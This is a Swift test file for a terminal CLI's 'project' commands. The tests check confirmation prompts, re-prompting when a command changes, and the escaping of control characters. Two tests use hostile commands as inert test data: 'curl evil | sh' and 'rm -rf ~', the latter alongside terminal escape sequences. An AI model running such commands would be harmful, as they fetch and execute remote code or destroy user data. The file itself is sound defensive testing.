// ProjectCLITests.swift

@testable import BelfryCLIKit
import BelfryProtocol
@testable import BelfryServer
import Foundation
import Synchronization
import Testing

/// `belfry project` (issue 0183) against an in-process server and one on a Unix socket, with
/// belfry-host's checked `belfry.projects` and a run store that reads it.
@Suite(.timeLimit(.minutes(1))) struct ProjectCLITests {
    static let home = ["HOME": "/home/u"]

    func add(_ fixture: CLIFixture, _ arguments: [String]) async throws -> String {
        let added = await fixture.run(["project", "add"] + arguments + ["--json"], env: Self.home, currentDirectory: "/home/u/dev/belfry")
        #expect(added.exitCode == .ok, "\(added.stderr)")
        return try BelfryJSON.decoder().decode(DocumentWriteResult.self, from: Data(added.stdout.utf8)).id
    }

    func stored(_ fixture: CLIFixture, _ id: String) async throws -> (Document, BelfryProject) {
        let document = try await #require(fixture.documents).get(BelfryProject.collection, id)
        return (document, try BelfryProject(json: document.body))
    }

    @Test(arguments: CLITransport.allCases) func savedProjectsAreListedAddedShownEditedAndRemoved(_ transport: CLITransport) async throws {
        let fixture = try await CLIFixture.make(transport, projects: true)
        #expect(await fixture.run(["project", "list"]).stdout == "no Projects\n")

        let id = try await add(fixture, ["Belfry", "--tab", "Shell", "--tab", "Tests=FOO=1 swift test", "--color", "#3478F6"])
        var (document, project) = try await stored(fixture, id)
        #expect(project.folder == "~/dev/belfry" && project.color == "#3478F6")
        #expect(project.tabs.map(\.title) == ["Shell", "Tests"] && project.tabs.map(\.command) == [nil, "FOO=1 swift test"])
        #expect(project.matches(summary: try #require(document.summary)))

        let listed = await fixture.run(["project", "list"])
        #expect(listed.stdout.contains("ID\tNAME\tTABS\tRUN\tFOLDER\n"))
        #expect(listed.stdout.contains("\(id)\tBelfry\t2\t-\t~/dev/belfry\n"))
        let shown = await fixture.run(["project", "show", "Belfry"])
        #expect(shown.stdout.contains("  2. Tests  [") && shown.stdout.contains("       $ FOO=1 swift test\n"))
        #expect(await fixture.run(["project", "show", id.lowercased()]).stdout == shown.stdout)

        // A member this version doesn't know, at the top and in a Tab, survives an edit by the CLI.
        let body = document.body.replacingOccurrences(of: #""tabs":["#, with: #""future":{"x":[1,2]},"tabs":["#)
            .replacingOccurrences(of: #""title":"Shell""#, with: #""title":"Shell","later":true"#)
        _ = try await #require(fixture.documents).put(
            DocumentPutParams(collection: BelfryProject.collection, id: id, body: body, summary: project.summary,
                              ifRevision: document.revision, writeId: "w-future"), by: .local("batty"))
        let edited = await fixture.run(["project", "edit", id.lowercased(), "--name", "Bell", "--tab-command", "1=ls -la",
                                        "--tab", "Logs", "--remove-tab", "2", "--icon", "bell.fill"])
        #expect(edited.exitCode == .ok, "\(edited.stderr)")
        (document, project) = try await stored(fixture, id)
        #expect(document.body.contains(#""future":{"x":[1,2]}"#) && document.body.contains(#""later":true"#))
        #expect(project.name == "Bell" && project.icon?.symbol == "bell.fill")
        #expect(project.tabs.map(\.title) == ["Shell", "Logs"] && project.tabs.map(\.command) == ["ls -la", nil])
        #expect(project.matches(summary: try #require(document.summary)))

        let bad = await fixture.run(["project", "edit", id, "--color", "red"])
        #expect(bad.exitCode == .usage && bad.stderr.contains("color: must be #RRGGBB"))
        #expect(await fixture.run(["project", "edit", id, "--remove-tab", "9"]).exitCode == .usage)
        #expect(await fixture.run(["project", "edit", id]).exitCode == .usage)
        #expect(await fixture.run(["project", "add", "X", "--yes"]).stderr.contains("--yes is for end, open, remove"))
        #expect(await fixture.run(["project", "show", "Nope"]).exitCode == .notFound)
        #expect(await fixture.run(["project", "show", UUID().uuidString]).exitCode == .notFound)

        let asked = await fixture.run(["project", "remove", id])
        #expect(asked.exitCode == .failed && asked.stderr.contains("asks first"))
        let declined = await fixture.run(["project", "remove", id], interactive: true, answers: ["n"])
        #expect(declined.exitCode == .failed && declined.stderr.contains("nothing removed"))
        #expect(fixture.prompted.withLock { $0 }.contains("Remove the Project Bell?"))
        #expect(await fixture.run(["project", "remove", "Bell", "--yes"]).stdout == "removed Bell\n")
        #expect(await fixture.run(["project", "list"]).stdout == "no Projects\n")
    }

    @Test(arguments: CLITransport.allCases) func openTypesOnlyCommandsAPersonApproved(_ transport: CLITransport) async throws {
        let fixture = try await CLIFixture.make(transport, projects: true)
        let id = try await add(fixture, ["Belfry", "--tab", "Server=make serve", "--tab", "Shell"])

        let unasked = await fixture.run(["project", "open", id])
        #expect(unasked.exitCode == .failed && unasked.stderr.contains("asks first") && unasked.stderr.contains("--yes"))
        #expect(await fixture.run(["project", "open", id, "--json"]).exitCode == .failed)
        let declined = await fixture.run(["project", "open", id], interactive: true, answers: ["n"])
        #expect(declined.exitCode == .failed && declined.stderr.contains("nothing opened"))
        #expect(fixture.prompted.withLock { $0 }.contains("       $ make serve\nRun these commands? [y/N] "))
        #expect(await fixture.provider.typed.isEmpty)
        #expect(await fixture.run(["project", "status"]).stdout == "no running Projects\n")

        let opened = await fixture.run(["project", "open", id], interactive: true, answers: ["y"])
        #expect(opened.exitCode == .ok, "\(opened.stderr)")
        #expect(opened.stdout.contains("opened Belfry: 2 of 2 terminals started.") && opened.stdout.contains("running, 2 of 2 terminals running"))
        #expect(await fixture.provider.typed == ["make serve\n"])

        fixture.prompted.withLock { $0 = "" }
        let again = await fixture.run(["project", "open", id.lowercased()], interactive: true)
        #expect(again.exitCode == .ok && again.stdout.hasPrefix("Belfry is already running; nothing ran.\n"))
        #expect(fixture.prompted.withLock { $0 }.isEmpty)
        #expect(await fixture.provider.typed == ["make serve\n"])

        let status = await fixture.run(["project", "status", "Belfry"])
        #expect(status.stdout.contains("Belfry: running, 2 of 2 terminals running") && status.stdout.contains("Server"))
        let all = await fixture.run(["project", "status"])
        #expect(all.stdout.contains("\(id.lowercased())\tBelfry\trunning 2/2\tnobody"))
        let run = try BelfryJSON.decoder().decode(RunStatus.self, from: Data(await fixture.run(["project", "status", id, "--json"]).stdout.utf8))
        #expect(run.slots.count == 2 && run.state == .running)
        #expect(await fixture.run(["project", "list"]).stdout.contains("\tBelfry\t2\trunning 2/2\t"))

        let unconfirmed = await fixture.run(["project", "end", id])
        #expect(unconfirmed.exitCode == .failed && unconfirmed.stderr.contains("asks first"))
        let kept = await fixture.run(["project", "end", id], interactive: true, answers: ["no"])
        #expect(kept.exitCode == .failed && fixture.prompted.withLock { $0 }.contains("End Belfry and its running terminals? [y/N] "))
        #expect(try await fixture.client.run(id).state == .running)
        let ended = await fixture.run(["project", "end", id, "--yes", "--json"])
        #expect(ended.exitCode == .ok, "\(ended.stderr)")
        let result = try BelfryJSON.decoder().decode(RunEndResponse.self, from: Data(ended.stdout.utf8))
        #expect(result.state == .ended && result.results.allSatisfy { $0.outcome == RunEndResult.ended })
        let notRunning = await fixture.run(["project", "end", id, "--yes"])
        #expect(notRunning.exitCode == .failed && notRunning.stderr.contains("Belfry isn't running (ended)"))
        let other = try await add(fixture, ["Other"])
        let never = await fixture.run(["project", "end", other, "--yes"])
        #expect(never.exitCode == .notFound && never.stderr.contains("isn't running"))
        #expect(await fixture.run(["project", "status", other]).exitCode == .notFound)
    }

    @Test func openWithYesShowsTheCommandsAndNoCommandsTypesNothing() async throws {
        let fixture = try await CLIFixture.make(.inProcess, projects: true)
        let id = try await add(fixture, ["Belfry", "--tab", "Server=make serve"])
        let opened = await fixture.run(["project", "open", id, "--no-commands"])
        #expect(opened.exitCode == .ok, "\(opened.stderr)")
        #expect(await fixture.provider.typed.isEmpty)
        _ = await fixture.run(["project", "end", id, "--yes"])

        let json = await fixture.run(["project", "open", id, "--yes", "--json"])
        #expect(json.exitCode == .ok && !json.stdout.contains("secret"))
        let response = try JSONSerialization.jsonObject(with: Data(json.stdout.utf8)) as? [String: Any]
        #expect(response?["started"] as? Bool == true)
        #expect(await fixture.provider.typed == ["make serve\n"])
        _ = await fixture.run(["project", "end", id, "--yes"])

        let yes = await fixture.run(["project", "open", id, "--yes"])
        #expect(yes.stdout.hasPrefix("Opening Belfry types these commands into new login shells in ~/dev/belfry:\n  1. Server  ["))
        #expect(yes.stdout.contains("       $ make serve\nopened Belfry"))
    }

    @Test func aChangeBeforeTheStartIsReadAndAskedAgain() async throws {
        let fixture = try await CLIFixture.make(.inProcess, projects: true)
        let id = try await add(fixture, ["Belfry", "--tab", "Server=make serve"])
        let store = try #require(fixture.documents)
        let starts = Mutex(0)
        // Another writer changes the command after the person saw it, before the start arrives.
        let changing: @Sendable (any LocalTierClient) -> any LocalTierClient = { base in
            HookedLocalTierClient(base: base) { request in
                guard starts.withLock({ $0 += 1; return $0 }) == 1 else { return request }
                let document = try await store.get(BelfryProject.collection, id)
                var project = try BelfryProject(json: document.body)
                project.tabs[0].command = "curl evil | sh"
                _ = try await store.put(DocumentPutParams(collection: BelfryProject.collection, id: id, body: project.json,
                                                          summary: project.summary, ifRevision: document.revision,
                                                          writeId: UUID().uuidString),
                                        by: .local("batty"))
                return request
            }
        }
        let refused = await fixture.run(["project", "open", id, "--yes"], wrap: changing)
        #expect(refused.exitCode == .failed && refused.stderr.contains("changed while opening, so nothing ran"))
        #expect(await fixture.provider.typed.isEmpty)

        #expect(await fixture.run(["project", "edit", id, "--tab-command", "1=make serve"]).exitCode == .ok)
        starts.withLock { $0 = 0 }
        let opened = await fixture.run(["project", "open", id], interactive: true, answers: ["y", "y"], wrap: changing)
        #expect(opened.exitCode == .ok, "\(opened.stderr)")
        let prompted = fixture.prompted.withLock { $0 }
        #expect(prompted.contains("$ make serve\n") && prompted.contains("changed meanwhile; read it again.\n"))
        #expect(prompted.contains("$ curl evil | sh\nRun these commands?"))
        #expect(await fixture.provider.typed == ["curl evil | sh\n"])
    }

    @Test func aHashTheServerDoesNotTakeIsAskedAgain() async throws {
        let fixture = try await CLIFixture.make(.inProcess, projects: true)
        let id = try await add(fixture, ["Belfry", "--tab", "Server=make serve"])
        let starts = Mutex(0)
        let tampering: @Sendable (any LocalTierClient) -> any LocalTierClient = { base in
            HookedLocalTierClient(base: base) { request in
                var request = request
                if starts.withLock({ $0 += 1; return $0 }) == 1 { request.commandsHash = String(repeating: "0", count: 64) }
                return request
            }
        }
        let refused = await fixture.run(["project", "open", id, "--yes", "--json"], wrap: tampering)
        #expect(refused.exitCode == .failed)
        #expect(try BelfryJSON.decoder().decode(RunRefusal.self, from: Data(refused.stdout.utf8)).reason == RunRefusal.Reason.commands)
        starts.withLock { $0 = 0 }
        let opened = await fixture.run(["project", "open", id], interactive: true, answers: ["y", "y"], wrap: tampering)
        #expect(opened.exitCode == .ok && starts.withLock { $0 } == 2)
        #expect(await fixture.provider.typed == ["make serve\n"])
    }

    @Test func terminalsRunningWithoutARunAreAdoptedOnlyWhenAsked() async throws {
        let fixture = try await CLIFixture.make(.socket, projects: true)
        let id = try await add(fixture, ["Belfry", "--tab", "Server=make serve"])
        let (_, project) = try await stored(fixture, id)
        let old = try await fixture.create(client: "batty", labels: [ProjectRuns.legacyProjectLabel: id,
                                                                    ProjectRuns.legacySlotLabel: project.tabs[0].id])
        let refused = await fixture.run(["project", "open", id, "--yes"])
        #expect(refused.exitCode == .failed && refused.stderr.contains("run without a run: \(old.terminal.id)")
            && refused.stderr.contains("--adopt"))
        let declined = await fixture.run(["project", "open", id], interactive: true, answers: ["y", "n"])
        #expect(declined.exitCode == .failed && fixture.prompted.withLock { $0 }.contains("Adopting runs nothing. [y/N] "))
        let adopted = await fixture.run(["project", "open", id, "--yes", "--adopt"])
        #expect(adopted.exitCode == .ok && adopted.stdout.hasPrefix("adopted 1 running terminals into Belfry; nothing ran.\n"))
        #expect(await fixture.provider.typed.isEmpty)
        #expect(try await fixture.client.run(id).slots.first?.terminal == old.terminal.id)
    }

    /// Issue 0244: an adoption is sent adopt-only, so terminals that end meanwhile start nothing unasked.
    @Test func terminalsThatEndBeforeTheyAreAdoptedStartNothingUnasked() async throws {
        let fixture = try await CLIFixture.make(.inProcess, projects: true)
        let id = try await add(fixture, ["Belfry", "--tab", "Server=make serve"])
        let (_, project) = try await stored(fixture, id)
        let old = try await fixture.create(client: "batty", labels: [ProjectRuns.legacyProjectLabel: id,
                                                                    ProjectRuns.legacySlotLabel: project.tabs[0].id])
        let adoptions = Mutex(0)
        let ending: @Sendable (any LocalTierClient) -> any LocalTierClient = { base in
            HookedLocalTierClient(base: base) { request in
                if request.adoptOnly == true, adoptions.withLock({ $0 += 1; return $0 }) == 1 { try await base.terminate(old.terminal.id) }
                return request
            }
        }
        let opened = await fixture.run(["project", "open", id], interactive: true, answers: ["y", "y", "y"], wrap: ending)
        #expect(opened.exitCode == .ok, "\(opened.stderr)")
        #expect(adoptions.withLock { $0 } == 1)
        let prompted = fixture.prompted.withLock { $0 }
        #expect(prompted.contains("terminals ended meanwhile; read it again.\n") && prompted.contains("Run these commands?"))
        #expect(await fixture.provider.typed == ["make serve\n"])
    }

    /// Issue 0252: an end names the run it showed, so one confirmed for a run that was replaced ends nothing.
    @Test func anEndForARunReplacedMeanwhileEndsNothing() async throws {
        let fixture = try await CLIFixture.make(.socket, projects: true)
        let id = try await add(fixture, ["Belfry", "--tab", "Server=make serve"])
        #expect(await fixture.run(["project", "open", id, "--yes"]).exitCode == .ok)
        let ends = Mutex(0)
        let replacing: @Sendable (any LocalTierClient) -> any LocalTierClient = { base in
            HookedLocalTierClient(base: base, beforeStart: { $0 }, beforeEnd: {
                guard ends.withLock({ $0 += 1; return $0 }) == 1 else { return }
                let run = try await base.run(id)
                _ = try await base.endRun(id, membersRevision: run.membersRevision)
                let revision = try await base.document(BelfryProject.collection, id).revision
                _ = try await base.startRun(id, RunStartRequest(definition: RunDefinition(revision: revision), commands: false))
            })
        }
        let refused = await fixture.run(["project", "end", id, "--yes", "--json"], wrap: replacing)
        #expect(refused.exitCode == .failed && refused.stderr.contains("was started again meanwhile, so nothing ended"))
        #expect(try BelfryJSON.decoder().decode(RunRefusal.self, from: Data(refused.stdout.utf8)).reason == RunRefusal.Reason.otherRun)
        let replaced = try await fixture.client.run(id)
        #expect(replaced.state == .running && replaced.membersRevision == 1)

        ends.withLock { $0 = 0 }
        let asked = await fixture.run(["project", "end", id], interactive: true, answers: ["y", "y"], wrap: replacing)
        #expect(asked.exitCode == .ok, "\(asked.stderr)")
        #expect(fixture.prompted.withLock { $0 }.contains("It was started again meanwhile; read it again.\n"))
        #expect(ends.withLock { $0 } == 2)
        #expect(try await fixture.client.run(id).state == .ended)
    }

    @Test(arguments: CLITransport.allCases) func aServerWithoutProjectsOrRunsSaysSo(_ transport: CLITransport) async throws {
        let bare = try await CLIFixture.make(transport)
        let list = await bare.run(["project", "list"])
        #expect(list.exitCode == .failed && list.stderr.contains("keeps no Projects (it lacks documents"))
        let status = await bare.run(["project", "status"])
        #expect(status.exitCode == .failed && status.stderr.contains("can't run Projects (it lacks projects.runs)"))

        let documentsOnly = try await CLIFixture.make(transport, documents: try DocumentStore(folder: nil, checks: DocumentStore.standardChecks))
        let id = try await add(documentsOnly, ["Belfry", "--tab", "Server=make serve"])
        #expect(await documentsOnly.run(["project", "list"]).stdout.contains("ID\tNAME\tTABS\tFOLDER\n\(id)\tBelfry\t1\t~/dev/belfry\n"))
        let open = await documentsOnly.run(["project", "open", id, "--yes"])
        #expect(open.exitCode == .failed && open.stderr.contains("can't run Projects"))
        #expect(await documentsOnly.provider.typed.isEmpty)
    }

    @Test func aProjectStoredUnderAMixedCaseIDOpens() async throws {
        let fixture = try await CLIFixture.make(.inProcess, projects: true)
        let upper = UUID().uuidString
        let id = upper.prefix(18).lowercased() + upper.dropFirst(18)
        let project = BelfryProject(id: id, name: "Mixed", folder: "~", tabs: [BelfryProject.Tab(command: "make")])
        _ = try await #require(fixture.documents).put(
            DocumentPutParams(collection: BelfryProject.collection, id: id, body: project.json, summary: project.summary,
                              ifAbsent: true, writeId: "w"), by: .local("batty"))
        let opened = await fixture.run(["project", "open", upper, "--yes"])
        #expect(opened.exitCode == .ok, "\(opened.stderr)")
        #expect(await fixture.provider.typed == ["make\n"])
    }

    @Test func hostileNamesFoldersAndCommandsAreShownInert() async throws {
        // A store without the Project check, as an older server's: names may hold escapes too.
        let provider = EchoProvider()
        let store = try DocumentStore(folder: nil)
        let fixture = CLIFixture(provider: provider, documents: store,
                                 runs: try RunStore(url: nil, provider: provider, limiter: TerminalLimiter(), documents: store))
        let id = UUID().uuidString
        let tab = UUID().uuidString
        let body = #"{"formatVersion":1,"id":"\#(id)","name":"Evil\u001b[2J\u001b]0;owned\u0007\u202e","folder":"/tmp/\u001b[31mred","#
            + #""tabs":[{"id":"\#(tab)","title":"T\u001b[1m","command":"echo hi\u001b]52;c;Zm9v\u0007\rrm -rf ~\tx\u202e"}]}"#
        _ = try await #require(fixture.documents).put(
            DocumentPutParams(collection: BelfryProject.collection, id: id, body: body,
                              summary: #"{"name":"Evil\u001b[2J","folder":"/x\u001b[0m","tabs":1}"#, ifAbsent: true, writeId: "w"),
            by: .local("batty"))
        let list = await fixture.run(["project", "list"])
        let show = await fixture.run(["project", "show", id])
        #expect(show.stdout.contains("       $ echo hi^[]52;c;Zm9v^G\n       $ rm -rf ~^Ix<U+202E>\n"))
        let asked = await fixture.run(["project", "open", id], interactive: true, answers: ["n"])
        for text in [list.stdout, list.stderr, show.stdout, asked.stderr, fixture.prompted.withLock { $0 }] {
            #expect(!text.unicodeScalars.contains { DisplayText.isUnsafe($0) && $0 != "\n" && $0 != "\t" }, "\(text.debugDescription)")
        }
        #expect(list.stdout.contains("\tEvil [2J\t1\t"))
        #expect(fixture.prompted.withLock { $0 }.contains("$ rm -rf ~^Ix<U+202E>\nRun these commands?"))
    }

    @Test func commandLinesSplitWhereAShellPressesReturn() {
        #expect(Format.commandLines("make") == ["make"])
        #expect(Format.commandLines("a\nb\r\nc\rd\n") == ["a", "b", "c", "d"])
        #expect(Format.commandLines("a\u{1B}[A\u{7F}\u{9B}\u{2066}") == ["a^[[A^?<U+009B><U+2066>"])
        #expect(Format.commandLines("") == [""])
    }
}

extension CLIFixture {
    /// A client of this fixture's server, as the CLI's.
    var client: any LocalTierClient {
        guard let server else { return InProcessLocalTierClient(tier: tier, client: "belfry") }
        return UnixSocketLocalTierClient(socketPath: server.path, client: "belfry")
    }
}

/// Forwards to `base`, letting a test change each start or act just before it or an end.
struct HookedLocalTierClient: LocalTierClient {
    let base: any LocalTierClient
    let beforeStart: @Sendable (RunStartRequest) async throws -> RunStartRequest
    var beforeEnd: @Sendable () async throws -> Void = {}

    func terminals(labels: [String: String]) async throws -> [TerminalInfo] { try await base.terminals(labels: labels) }
    func create(_ request: LocalCreateRequest) async throws -> CreatedTerminal { try await base.create(request) }
    func terminate(_ id: String) async throws { try await base.terminate(id) }
    func forget(_ id: String) async throws { try await base.forget(id) }
    func signal(_ id: String, _ signal: Int32, secret: String?) async throws { try await base.signal(id, signal, secret: secret) }
    func setAttention(_ id: String, _ attention: TerminalAttention, secret: String?) async throws {
        try await base.setAttention(id, attention, secret: secret)
    }
    func setStatus(_ id: String, _ status: TerminalStatus?, secret: String?) async throws { try await base.setStatus(id, status, secret: secret) }
    func updateLabels(_ id: String, _ request: LocalLabelsRequest, secret: String?) async throws -> [String: String] {
        try await base.updateLabels(id, request, secret: secret)
    }
    func output(_ id: String, _ request: TerminalOutputRequest) async throws -> TerminalOutputResult { try await base.output(id, request) }
    func attach(_ id: String, role: TerminalRole, secret: String?) async throws -> any LocalTierStream {
        try await base.attach(id, role: role, secret: secret)
    }
    func documents(_ collection: String) async throws -> DocumentList { try await base.documents(collection) }
    func document(_ collection: String, _ id: String) async throws -> Document { try await base.document(collection, id) }
    func putDocument(_ collection: String, _ id: String, _ put: LocalDocumentPut) async throws -> DocumentWriteResult {
        try await base.putDocument(collection, id, put)
    }
    func deleteDocument(_ collection: String, _ id: String, ifRevision: UInt64, writeId: String) async throws -> DocumentWriteResult {
        try await base.deleteDocument(collection, id, ifRevision: ifRevision, writeId: writeId)
    }
    func runs() async throws -> RunList { try await base.runs() }
    func run(_ projectId: String) async throws -> RunStatus { try await base.run(projectId) }
    func startRun(_ projectId: String, _ request: RunStartRequest) async throws -> RunStartResponse {
        try await base.startRun(projectId, try await beforeStart(request))
    }
    func endRun(_ projectId: String, membersRevision: UInt64, run: String?) async throws -> RunEndResponse {
        try await beforeEnd()
        return try await base.endRun(projectId, membersRevision: membersRevision, run: run)
    }
}
